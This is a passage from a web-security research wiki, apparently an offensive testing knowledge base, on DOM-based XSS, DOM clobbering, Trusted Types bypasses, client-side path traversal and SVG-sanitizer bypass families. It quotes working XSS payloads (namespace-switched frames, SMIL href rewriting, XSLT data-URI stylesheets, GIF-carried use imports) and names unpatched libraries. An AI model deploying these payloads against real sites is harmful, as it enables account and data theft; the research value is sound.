research spend $5.60), inspired by the PortSwigger "DOM Invader v3"
announcement (Gareth Heyes, 2026-12-11; DOM Invader 3 / internal 3.5.0
landed in Burp 2026.12.1, usable in 2026.12.2) but researching beyond
the tool to the underlying platform facts. Every claim below is
verified against a primary source (WHATWG/W3C specs, MDN, web.dev,
PortSwigger research, DOMPurify README, OSV/GHSA advisory records);
my brief's "clobber digit" term was refused by the research (no
primary source uses that label — the anchor-coercion technique is the
real one). Extends 0.1/0.2, 1.x, 3.2/3.3, the sink inventory, and the
appendix; no existing content altered beyond the frontmatter bump.*

### 2.1 The sink/defense boundary, stated precisely (extends 3.2/3.3)

- **CSP `script-src` never gates the HTML *write*.** It constrains
  script sources — `<script src>`, inline blocks, event-handler
  attributes, `javascript:` navigations, and runtime compilation
  (`eval`, `Function`, string `setTimeout`/`setInterval` via
  `'unsafe-eval'`). Writing a string into `innerHTML` /
  `insertAdjacentHTML` / `document.write` is HTML *parsing*, not a
  script source — the write always proceeds; what CSP can refuse is
  the *execution* of what the injected markup tries to run. The
  operative triage question is never "does CSP stop innerHTML" (it
  does not) but "does CSP stop what my markup then executes."
  **Trusted Types is the only CSP-family mechanism that gates the
  write itself** — `require-trusted-types-for 'script'` makes the sink
  throw a `TypeError` on any plain string, regardless of content.
- **Carry the three-verdict model** for "will the defense stop my
  payload": **Not blocked** (nothing in the policy stops this sink —
  prioritise); **Restricted** (the write lands but inline
  scripts/handlers are refused — the verdict is naming your bypass
  class: script gadgets, dangling markup); **Blocked** (policy
  prediction, e.g. `eval` without `'unsafe-eval'` — still defeatable
  via a reachable gadget or policy injection); **Blocked (seen)**
  (the browser actually reported a CSP violation on this exact call —
  ground truth, the strongest dead-sink signal). CSP and TT control
  sinks **per sink, not per page**.
- **Trusted Types went Baseline February 2026** — Firefox 148
  (2026-02-24, default-on) and Safari 26 completed Chromium's
  years-old lead. Enforcement is CSP-delivered and secure-context-only
  (HTTPS/localhost), with a `Report-Only` staging variant. A sink
  `TypeError` is now a likely cross-browser signal; absence of one
  still means nothing (partial real-world adoption).
- **The TT bypass surface is the policy code.** An identity default
  policy (`createHTML: s => s`) re-opens every HTML sink while
  "having Trusted Types"; a reachable named policy with insufficient
  sanitization is a direct string→sink channel; a lax `trusted-types`
  directive (`*`, `'allow-duplicates'`) widens who can mint policies.
  This is 3.3's "lax or injectable policy" with the primitives named.

### 2.2 DOM clobbering — the markup-only source family (new in 0.2/Phase 3)

- **The primitive (WHATWG named-access).** An injected element's `id`
  — or `name` on `embed`/`form`/`img`/`object` — becomes a property of
  `window` (and `document`), shadowing an undefined global. One
  element matches → the property *is* that element; several share the
  name → an `HTMLCollection`, which is how multi-level clobbering is
  built. `window.cfg || {}` followed by `cfg.url` into a sink is the
  canonical shape: **an HTML-injection primitive, no script needed**,
  that survives any sanitizer permitting `id`/`name`.
- **The shapes ladder:** one-level `<a id=X>`; two anchors sharing an
  id with the second `name=url` (`window.cfg.url`); form/child
  relationships (`<form id=x><output id=y>` → `x.y.value`); three
  levels with two forms; `RadioNodeList` array-likes; and the
  attribute-filter bypass — `<input id=attributes>` inside a form
  clobbers `form.attributes`, so a client-side filter looping
  attributes to strip handlers finds nothing and leaves `onclick`
  live.
- **Getting a string out of a clobber:** a clobbered element coerces
  via `toString` — an anchor coerces to its `href`, delivering a
  chosen URL. The browser URL-encodes anchor hrefs (stripping `<>`);
  the workaround is a non-special scheme (`<a id=x href="abc:<>">` →
  `x` stringifies to `abc:<>`), with `<base>`-tag variants extending
  the smuggle. Anchor `username`/`password` components are separately
  readable.
- **DOMPurify current defaults:** `ALLOW_DATA_ATTR` **true** (data-*
  survives — see 2.3); `SANITIZE_NAMED_PROPS` **false** — custom-global
  clobbering is *not* neutralized by default (only built-in-API
  clobbering is, via `SANITIZE_DOM`). A DOMPurify-defaults target is
  still clobberable on its own globals.
- **The `document.currentScript`-shadowing gadget family (verified
  anchors):** bundler runtimes resolve their base URL via
  `document.currentScript`, which a named element shadows —
  Rollup CVE-2024-47068 (fixed 2.79.2/3.29.5/4.22.4), webpack
  CVE-2024-43788 (<5.94.0, the `AutoPublicPathRuntimeModule` gadget),
  Vite CVE-2024-45812 (cjs/iife/umd builds) — all clobber→attacker
  script URL, all CWE-79. Sanitizer-side: DOMPurify CVE-2026-49459
  (≤3.4.5, fixed 3.4.6) — `IN_PLACE` sanitization of a clobbered
  `<form>` root short-circuits attribute sanitization and leaves the
  handler live; **string-mode `sanitize()` is not affected**.

### 2.3 HTML attribute script gadgets — the data-* read-flow (new family)

A planted element whose *attributes* the page reads can drive a sink
with no markup breakout: `script.src = el.dataset.src`;
`$(el).attr('data-html')` into `.html()`;
`document.querySelector('div[data-src]')` trusting the planted
element's attribute. Because DOMPurify keeps `data-*` by default and
CSP that blocks inline script doesn't care about inert attributes,
the attribute is sanitizer-inert but page-JS-live — **the page's own
trusted code does the execution** (the script-gadget class, Lekies/
Kotowicz CCS 2017 lineage). Verified precondition anchor: MediaWiki
CVE-2025-61638 — `data-*` attributes "almost completely bypass" the
attribute sanitizer and reach the rendered DOM intact (fixed
1.39.14/1.43.4/1.44.1). For a script-loading gadget the payload URL is
`data:,alert(1)//.js` — `javascript:` does not run in `script.src`.

### 2.4 Request sinks, client-side path traversal, and JSON-source hijacking (a new sink class)

- **A source that controls *where* a request goes is a first-class
  sink.** The class: `fetch`, `XMLHttpRequest`, `WebSocket`,
  `EventSource`, `navigator.sendBeacon`, and the base argument of
  `new URL(path, base)`. Nothing is parsed as markup, yet the
  exploitation is as strong as an `innerHTML` hit: redirect the API
  call to attacker infrastructure to capture the request (and whatever
  bearer/cookie it carries), or to serve a controlled response the
  page then trusts.
- **Client-side path traversal (CSPT) and CSPT2CSRF** (Doyensec,
  2024): when a client-controlled value (query, fragment, path
  segment, stored data) is concatenated into the request *path*,
  `../` reroutes the request to a different same-origin endpoint —
  still carrying the victim's cookies and any auto-attached CSRF
  token. A GET primitive reading an `id` from the URL chains with a
  state-changing POST primitive to drive actions **past SameSite and
  token checks** — CSPT "resuscitating" CSRF.
- **JSON/XML source hijacking (the WAF-complete bypass):** when a URL
  parameter controls the *base* a page loads its JSON from, pointing
  it at your server serves malicious JSON the page parses and feeds to
  a sink — the payload never transits the target server. Hunt it by
  instrumenting `JSON.parse`/`Response.json()`/`DOMParser`/
  `responseXML` reads and asking which URL parameter steers their
  source.

### 2.5 The newer sink set (extends the 0.2 inventory)

`Element.setHTMLUnsafe()` / `ShadowRoot.setHTMLUnsafe()` — parse a
string as HTML with **no sanitization** ("injection sinks" per MDN),
and unlike `innerHTML` they **parse declarative shadow roots** from
the input; the safe twin `setHTML()` sanitizes — the pair's presence
is a direct tell (`setHTML()` = safe, `setHTMLUnsafe()` = not). A
shadow root's own `innerHTML`; `srcdoc` set via `setAttribute` (the
inline document runs in the **embedder's origin** without `sandbox` —
origin-executing, and a TT sink); `Range.createContextualFragment()`;
`DOMParser.parseFromString`; and the URL sinks `object.data`,
`embed.src`, `base.href` (repointing relative script/link/form URLs —
the DOM-sink twin of the 3.2 CSP `base-uri`/`object-src` rows).
Injected `<script>` still does not run through these HTML sinks — the
`img`/`svg` `onerror`/`onload` primitives from 1.2 apply unchanged.

### 2.6 Web-message channels beyond window.postMessage (extends 0.2)

The message-listener surface extends to **BroadcastChannel**
(same-origin-only — the trust boundary is the origin itself; the
finding is reachability from an attacker-controlled same-origin
context, not an origin check), **MessagePort/MessageChannel**
(capability-based: the origin check must happen at the *handshake* —
the window message that delivered the port; a handshake accepting a
port with target origin `*` leaks the capability), **SharedWorker**
ports (`onconnect` typically trusts `e.data` with no validation), and
dedicated/service workers. Verified anchor: locize Client SDK
CVE-2026-41886 (fixed 4.0.21, CWE-346) — the InContext editor's
listener gated only on `event.data.sender`, a value inside the
attacker's payload, not the browser-enforced origin → cross-origin
DOM XSS. Two recurring fix-shape failures to probe for: validating
`event.source` instead of `event.origin`, and substring origin checks
(`event.origin.includes("example.com")` passes from
`example.com.attacker.example`).

### 2.7 The v3-tooling operator deltas (appendix + 0.1)

- **The canary-follow character audit** (refines 0.1's
  surviving-character record): send each parameter as
  `canary'"<>\canary`; classify each probe character as it lands —
  as-is / encoded (to what) / removed. The surviving set *names* the
  context. **The backslash goes last on purpose:** a page that escapes
  quotes but not backslashes shows `\'` and `\` as-is — exactly the
  JS-string breakout where your `\'` becomes `\\'` and re-opens the
  string.
- **DOM Invader v3** is no longer a flow-tracer — it runs active
  hidden-frame scans (closed shadow root, invisible to the page's
  analytics; default 5 requests/sec; optional CSP/X-Frame-Options
  stripping on scan frames only): per-parameter scanning including
  *absent* parameters the page asks `URLSearchParams` for; DOM
  clobbering of recorded undefined globals; HTML-attribute gadget
  scanning with selector-planted elements; JSON/XML property tainting
  (start and end of each value — URL sinks only matter at the start);
  prototype-pollution gadget scanning with custom technique templates;
  memory search for URLs and canary destinations; message
  interception + origin spoofing on all channels above. The **Confirm**
  action fires a per-run-numbered alert in a background tab — a
  stray page alert cannot false-confirm; it is the tool form of 1.4's
  echo-≠-execution discipline. Debugger-backed: worker sink
  instrumentation, canary-in-requests (the CSPT finder), real trusted
  events for `isTrusted`-gated handlers, break-at-the-call-statement
  on minified bundles with source-map mapping.
- **The agent command API** (agents drive everything above over CDP
  via `self.domInvader.call(command, params)`): `tasks.list` /
  `tasks.get` (each job's settings + ordered playbook),
  `settings.forTask`, `tabs.list`, `findings.wait`/`findings.list`/
  `findings.confirm`, with findings carrying `nextSteps` (best-first
  commands). Caveat: the official command-API docs page was **404 at
  research time** — the command set is grounded in the research post
  alone, and the wire format is undocumented; expect renames. The same
  surface ships as **Burp MCP** (Agents → Connect MCP agent; Claude
  Code and Codex named as clients).
- DOM Invader 3 (internal 3.5.0) landed in Burp **2026.12.1** and
  became usable in **2026.12.2** (the fix for "could not be turned
  on") — the appendix's flow-tracer description is superseded.

### 2.8 Sanitizer currency (extends 3.3 and the appendix)

The DOMPurify advisory lineage now has precise version gates:
**< 3.2.4** (template-literal mXSS, CVE-2025-26791), **< 3.2.7**
(`SAFE_FOR_XML` rawtext breakout, CVE-2025-15599 — attribute values
with closing rawtext tags execute when output lands in rawtext
elements), **< 3.4.6** (the IN_PLACE clobbering bypass, 2.2 above),
and the **entire 2.x line** — 2.5.3–2.5.8 was never patched for the
rawtext class. "Current sanitizer" in remediation means **3.4.6+**,
and a 2.x pin is itself a reportable finding.

### References (Supplement 2, added 2026-12-16)

- PortSwigger, DOM Invader v3 (Gareth Heyes, 2026-12-11) — https://portswigger.net/research/dom-invader-v3
- Burp release notes 2026.12.1/.2 — https://portswigger.net/burp/releases/professional-community-2026-12-2
- WHATWG HTML, named access on the Window object — https://html.spec.whatwg.org/multipage/nav-history-apis.html#named-access-on-the-window-object
- PortSwigger WSA, DOM clobbering — https://portswigger.net/web-security/dom-based/dom-clobbering
- PortSwigger, DOM Clobbering strikes back — https://portswigger.net/research/dom-clobbering-strikes-back
- OWASP DOM Clobbering Prevention Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/DOM_Clobbering_Prevention_Cheat_Sheet.html
- Cure53 DOMPurify README (defaults + advisory lineage) — https://github.com/cure53/DOMPurify
- MDN, Element.setHTMLUnsafe / ShadowRoot.setHTMLUnsafe / iframe srcdoc — developer.mozilla.org
- W3C Trusted Types WD (sink tables, default-policy flow, policy-creation controls) — https://www.w3.org/TR/trusted-types/
- web.dev, Prevent DOM-based XSS with Trusted Types — https://web.dev/articles/trusted-types
- MDN, require-trusted-types-for (Baseline Feb 2026) — https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/require-trusted-types-for
- Doyensec, CSPT2CSRF — https://blog.doyensec.com/2024/07/02/cspt2csrf.html
- Lekies/Kotowicz et al., Script Gadgets (CCS 2017) — https://www.blackhat.com/docs/us-17/thursday/us-17-Lekies-Dont-Trust-The-DOM-Bypassing-XSS-Mitigations-Via-Script-Gadgets.pdf
- OSV/GHSA records: GHSA-gcx4-mw62-g8wm (Rollup CVE-2024-47068), GHSA-4vvj-4cpr-p986 (webpack CVE-2024-43788), GHSA-64vr-g452-qvp3 (Vite CVE-2024-45812), GHSA-r47g-fvhr-h676 (DOMPurify CVE-2026-49459), GHSA-w937-fg2h-xhq2 (locize CVE-2026-41886), GHSA-vhxf-7vqr-mrjg (DOMPurify CVE-2025-26791), GHSA-v8jm-5vwx-cfxm (DOMPurify CVE-2025-15599), CVE-2025-61638 (MediaWiki) — osv.dev
- MDN BroadcastChannel / MessageChannel / MessagePort / SharedWorker — developer.mozilla.org

*Supplement added 2026-12-16: DOM clobbering as a markup-only source family (named-access primitive, shapes ladder, string coercion, DOMPurify-default interplay, the currentScript-shadowing gadget CVE family), HTML attribute script gadgets (data-* read-flows, MediaWiki precondition anchor), the request-sink class (CSPT2CSRF, JSON-source hijacking as a WAF-complete bypass), the newer sink set (setHTMLUnsafe and its safe twin, sandboxless srcdoc origin execution, base/object/embed URL sinks), the expanded web-message channels with per-channel trust models and the locize origin-check anchor, the precise CSP/TT sink-blocking boundary with the three-verdict model, Trusted Types Baseline Feb 2026 and the createPolicy escape class, the DOM Invader v3 tool surface with its agent command API, the canary-follow character oracle, and the DOMPurify version-gate currency — merged from three dispatched deep-research reports (claude-opus-4-8, $5.60), every claim primary-source-verified; the brief's "clobber digit" term refused by the research; the command-API docs 404 caveat carried. Extends 0.1/0.2, 1.2/1.4, 3.2/3.3, and the appendix; no existing content altered beyond the frontmatter version/source/provenance bump.*

## Supplement 3 (2026-12-16) — Scalable Vector Grief: SVG-sanitizer bypass families

*Source: PortSwigger, "Scalable Vector Grief" (Gareth Heyes,
2026-10-27 — six of eight popular SVG sanitizers bypassed; DOMPurify and
darylldoyle/svg-sanitizer held) plus two dispatched deep-research
reports (claude-opus-4-8, $4.62) that engine-gated the payloads,
grounded the platform mechanics in WHATWG/W3C specs, and pulled the
advisory corpus. Payloads are post-sourced facts, quoted as the post
states them; everything beyond the post is primary-source-verified;
unverified leads were refused. Extends 1.2 (the svg-onload scope),
3.1/3.3 (the filter-evasion and sanitizer families), Supplement 1
item 3 (SVG upload carriers), and Supplement 2 §2.8 (sanitizer
currency); no existing content altered beyond the frontmatter bump.*

### 3.1 The engine gate comes first: XSLT is dead in Chromium, alive in Firefox/Safari

Two of the post's chains ride document-driven XSLT (3.5 below). The
engine map, checked 2026-12-16: **Chrome removed native XSLT in
Chrome 158 (2026-11-17)** — off on Stable for everyone except
Origin-Trial and Enterprise-Policy participants, with full removal
(Ch176, 2027-08-17) pending; Edge follows. **Firefox still executes
XSLT** (removal intent posted 2026-08-26, all-channels target Aug
2027; ESR 153 unaffected). **Safari still executes XSLT** (supportive
of removal, no date). Every XSLT payload below is a Firefox/Safari
probe, never a Chromium one — and the Firefox window is time-limited.

### 3.2 Namespace switching: the XML fact name-walking sanitizers cannot see

A standalone `image/svg+xml` document is parsed by the **XML parser**,
where every element carries its namespace and a child may override
its parent's default. So a single element inside an SVG root that
declares `xmlns="http://www.w3.org/1999/xhtml"` **is an HTML element
and renders as one** — `<svg …><frame
xmlns="http://www.w3.org/1999/xhtml"
src="javascript:alert(document.domain)"/></svg>` (an `<iframe
srcdoc>` variant works the same way). The platform asks "is this
HTML?" per node via `namespaceURI`; a sanitizer walking localNames
against an allowlist never asks, classifies the node as an unknown
SVG tag, and passes it. Note this is the *inverse* of 3.3's
namespace-confusion mXSS (an HTML round-trip reparse): here there is
no round-trip at all — it is a sanitizer parse gap, and the defense
is per-node namespace checking, not reparsing.

- The inline-`<svg>`-in-HTML counterpart is spec-named: the HTML
  parser's **integration points** are exactly `foreignObject`,
  `desc`, and `title` — descendants parse as HTML. `foreignObject`
  is the sanctioned door in both worlds, and a sanitizer must treat
  it identically in both.

### 3.3 The camelCase selector hazard

The HTML tokenizer lowercases tag names, but tree construction
restores SVG casing: the WHATWG adjustment table maps
`foreignobject` → `foreignObject` (also `lineargradient` →
`linearGradient`, `clippath` → `clipPath`, `textpath` → `textPath`,
the `fe*` primitives). In standalone XML the author writes the
camelCase form directly. Either way the node's `localName` is
camelCase — and CSS selector matching for SVG/MathML elements is
case-sensitive against that canonical form, so
`querySelectorAll('foreignobject')` **matches nothing**: the payload
`<svg …><foreignobject><img src=x
onerror=alert(1)></foreignobject></svg>` sails through. General
rule: a lowercased name lookup is unsound for **any** foreign-content
element whose canonical name is not all-lowercase —
`animateTransform`, `feImage`, `textPath` share the hazard. A
darylldoyle advisory (GHSA-m9xh-6747-9r6f) shows the same case-gap
in attribute space: mixed-case `xlink:HrEf` skips a `<use>` nesting
check.

### 3.4 SVG animation as a deferred attribute write: steering `href` to `javascript:`

SMIL animation elements are a **deferred write to another element's
attribute** — `<animate attributeName="href" values="…"/>` inside an
`<a>` sets that anchor's href when it runs, and `fill="freeze"`
persists the value for the rest of the document. A filter that
validates only static attributes and ignores
`attributeName`/`values` on animation tags never sees the href the
element will become:

- `<svg …><a><animate attributeName="href"
  values="JavaScript:alert(1)"/><text …>XSS</text></a></svg>` (beat
  Borewit/svg-sanitizer).
- Kevin Mizu's Safari `<animateTransform>` variant: Safari checks
  only that the target attribute is *animatable*, not that it is a
  transform attribute — `attributeName="href" type="invalid"
  values="XXX;javascript:alert(1)//" begin="0s" dur="0.1s"
  fill="freeze"` — with `type="invalid"` producing an empty
  transform prefix; the `values` list smuggles the `javascript:`
  frame past a start-only URL check. Requires interaction.
- This is an actively-exploited family, not a lab curiosity — the
  **sanitize-html** advisory line is three 2026 CVEs of the same
  shape: CVE-2026-84371 (flat-URL validation misses the
  `attributeName`-selected SMIL URL semantics, 1.9.0–2.17.7),
  CVE-2026-113657 (namespace-prefixed animation tag names skip the
  animation-element check, fixed 2.18.0), CVE-2026-145156
  (`attributeName` values with multiple colons bypass
  `allowedSchemes`, fixed 2.18.2). Server-side case: **Roundcube
  CVE-2025-68461** — stored XSS via the `animate` tag in an SVG mail
  attachment through `rcube_washtml`, CVSS 7.2, **CISA-KEV listed**.
  The browser-side DOMPurify twins: Mizu's Safari bypass fixed in
  3.2.7, and CVE-2026-116802 (XHTML parser-mode guard skip; a
  non-default-config hardening bug; fixed **3.4.17**) — the
  Supplement 2 §2.8 "3.4.6+" floor is superseded by **3.4.17+**.
- Distinguish from 3.1's `<animate onbegin>` row: that row carries
  *event handlers* on the animation element; this family *rewrites
  another element's attribute*. Different sink, same tag.

### 3.5 XSLT as the execution engine: two inert-looking carriers

- **The `<?xml-stylesheet?>` processing instruction** —
  `<?xml-stylesheet type="text/xsl"
  href="data:text/xsl;base64,…"??>` loads a self-contained stylesheet
  (base64 or URL-encoded) whose template builds the payload —
  `xsl:element name="{concat('scr','ipt')}"` assembles the tag name
  past static filters, and the script runs **in the document's
  origin**. Beat safe-svg, sanitize-svg, and SVG-Sanitizer. Engine
  gate per 3.1: Firefox/Safari only.
- **The Firefox `Link` response header** — a completely harmless XML
  body plus `Link: <data:application/xml,…>; rel="stylesheet";
  type="text/xsl"` executes in Firefox: the response *header* carries
  the stylesheet (an extension of Firefox's header-driven external
  CSS loading). Grounded in open Bugzilla 2041923 (sec-low,
  unpatched): Firefox's async stylesheet loader force-sets
  `text/xml` on the channel (`txMozillaStylesheetCompiler.cpp`), so
  the served MIME type and `X-Content-Type-Options: nosniff` are both
  bypassed — same-origin/CORS still apply. Operator framing: **an
  endpoint can be XSS-safe in its body and still ship XSS in a
  response header**; body sanitization is insufficient when the
  server also controls `Link`.

### 3.6 Safari imports image files as SVG via `<use>` — and the spec says it shouldn't

SVG 2 restricts `<use>` twice: same-origin references only ("this
specification does not allow cross-origin and data URL resource
requests in 'use'"), and "if the referenced element… is not an SVG
element, then the reference is invalid." **Safari deviates on the
type rule** — it parses a referenced non-SVG image file (a GIF whose
bytes contain `<g id="x"><image href="1"
onerror="alert(1)"/></g>`) as an SVG document and imports the
fragment when a sanitizer-clean host SVG does `<use
href="/path/test.gif#x"/>`. The carrier need not render as an image
to be importable (a true dual-rendering polyglot is blocked — "SVG
is a little too strict" — but that doesn't matter here); content-type
and magic-byte validators see a harmless GIF, and the same-origin
rule is satisfied by your own upload. Beat svg-hush, py-svg-hush,
  and safe-svg. Sanitizer lesson: **allowing `<use>` imports the
  trust of every writable same-origin path** — the indirection, not
  the host document, is the payload carrier. (Safari 27 also relaxed
  external `<use>` to reference whole SVG files without a fragment —
  the import surface keeps widening.)

### 3.7 The serializer side: validated trees that gain XSS on the way out

The Cloudflare `/cdn-cgi/image/` chain (Searchlight Cyber/Assetnote,
2026-10-28; no CVE) shows the *other* half of a sanitizer where bugs
live: `svg-hush` validates the parsed tree, then **reserializes**
with namespace-URI attributes emitted unescaped — a quote smuggled
into an `xmlns="…"` value breaks out *after* validation
(`<svg xmlns=""><a:script
xmlns:a="http://www.w3.org/1999/xhtml">…</a:script>`). The same
writeup's delivery stack: a **processing-instruction polyglot**
(`<?a ><script>…</script> a?>` — XML ends a PI at `?>`, HTML at the
first `>`, so the bytes are inert XML and live HTML, and
element-only walkers never visit PIs), then MIME-sniffed delivery
(no `Content-Type`, no `nosniff`, a `<!doctype html>` body sniffs as
HTML) and a cached-copy CSP strip via `Cache-Control:
no-cache="Content-Security-Policy"`. Two reusable lessons: a
validate-then-reserialize sanitizer must guarantee the output is the
exact validated tree, and the PI is a two-parser polyglot primitive
distinct from element-level tricks.

### 3.8 The status board, and why DOMPurify held

- **The six bypassed libraries** (sanitize-svg, Borewit/svg-sanitizer,
  safe-svg, mattkrick, alnorris/SVG-Sanitizer, cloudflare/svg-hush,
  py-svg-hush — plus the post-SVG-hush serializer bug) carried **no
  post-October advisory tied to these classes** at research time;
  absence of an advisory is not a patch — treat them as still
  bypassable until a release note names the class.
- **darylldoyle/svg-sanitizer "held"** but shipped ~10 advisories
  Sep–Oct 2026 of its own, overlapping the post's classes: the
  animateTransform-Safari fix (GHSA-q546-85r6-f39q), the
  entity-resolution `javascript:`-URL bypass (CVE-2026-107380, fixed
  1.0.0, CVSS 5.4 — an XML-vs-HTML5 entity mismatch), `url()` filter
  gaps (GHSA-3vh3-jf65-656w), and the mixed-case `xlink:HrEf` row in
  3.3. "Held then hardened," not immune.
- **Why DOMPurify held**: it checks **each node against its parent's
  actual namespace** (the wiki's standing rule — localName alone is
  unsound), walks integration-point descendants as live HTML, and the
  dangerous SVG tags (`foreignObject`, `animate`, `set`, `use`) sit
  on the `svgDisallowed` list by default — the namespace check
  machinery exists precisely for configs that re-allow them
  (`animateTransform` remains allowed, which is why the Mizu Safari
  route mattered historically; fixed at the URI filter since 3.2.7).
  `SAFE_FOR_XML` is the attribute-value tripwire (its regex catches
  comment/CDATA/rawtext closers), and the mXSS defense is the
  sanitize→serialize→**reparse**→inspect loop. The 2.x line remains
  outside all of this.

### References (Supplement 3, added 2026-12-16)

- PortSwigger, Scalable Vector Grief (Gareth Heyes, 2026-10-27) — https://portswigger.net/research/scalable-vector-grief
- Chrome for Developers, Removing XSLT for a more secure browser (Ch158 stable 2026-11-17, Ch176 full removal) — https://developer.chrome.com/docs/web-platform/deprecating-xslt
- Mozilla dev-platform, Intent to Unship: XSLT (2026-08-26; Bugzilla 1990759) — https://groups.google.com/a/mozilla.org/g/dev-platform/c/ZRyt5CzAGfA
- Bugzilla 2041923, XSLT stylesheet response MIME / nosniff enforcement bypass (open, sec-low) — https://bugzilla.mozilla.org/show_bug.cgi?id=2041923
- Kevin Mizu, DOMPurify ≤3.2.6 bypass via SMIL animateTransform on Safari (2026-08-17) — https://mizu.re/post/dompurify-bypass-smil-animatetransform-safari
- GHSA-c6gr-qvv4-5v3f / CVE-2026-116802, DOMPurify XHTML-mode SMIL-href (fix 3.4.17) — advisories.gitlab.com
- WHATWG HTML Standard, parsing (§13.2 XML/HTML parser split, §13.2.4.2 integration points, §13.2.6.5 SVG tag-name adjustment table) — https://html.spec.whatwg.org/multipage/parsing.html
- W3C SVG Animations Level 2 (attributeName, fill=freeze) + SVG 2 struct §5.5 (use restrictions) / linking — svgwg.org
- Cure53 DOMPurify wiki, Attack Classes & Bypass History + src/tags.ts (svgDisallowed) — github.com/cure53/DOMPurify
- darylldoyle/svg-sanitizer GitHub advisories (Sep–Oct 2026 wave) + CVE-2026-107380 (GitLab record) — github.com/darylldoyle/svg-sanitizer/security/advisories
- Searchlight Cyber/Assetnote, Cache Me If You Can: XSS in Cloudflare's /cdn-cgi/image/ (2026-10-28) — https://www.slcyber.io/research/cache-me-if-you-can-xss-in-cloudflares-cdn-cgi-image
- OSV: Roundcube CVE-2025-68461 (KEV), sanitize-html CVE-2026-84371 / CVE-2026-113657, VulnCheck: CVE-2026-145156 — osv.dev
- WebKit, Features for Safari 27.0 (external-use expansion) — webkit.org

*Supplement added 2026-12-16: the SVG-sanitizer bypass families from the Scalable Vector Grief research, engine-gated (XSLT removed in Chromium stable 158+, alive in Firefox/Safari with an Aug-2027 Firefox sunset), spec-grounded (XML namespace switching vs HTML integration points, the camelCase selector hazard with the WHATWG adjustment table, SMIL deferred attribute writes with fill=freeze persistence, the spec's own <use> same-origin/type rules vs Safari's image-import deviation), the advisory corpus (sanitize-html SMIL family ×3, Roundcube KEV'd, darylldoyle hardening wave, DOMPurify 3.2.7/3.4.17 gates superseding the 3.4.6 floor), the Firefox Link-header XSLT carrier with its open Bugzilla grounding, and the serializer-side escaping lesson — merged from two dispatched deep-research reports (claude-opus-4-8, $4.62) after the PortSwigger post supplied the payload families; payloads are post-sourced facts quoted as stated; unverified leads refused (a Firefox XSLT-output content-injection note dropped pending primary fetch). Extends 1.2, 3.1/3.3, Supplement 1 item 3, and Supplement 2 §2.8; no existing content altered beyond the frontmatter version/source/provenance bump.*
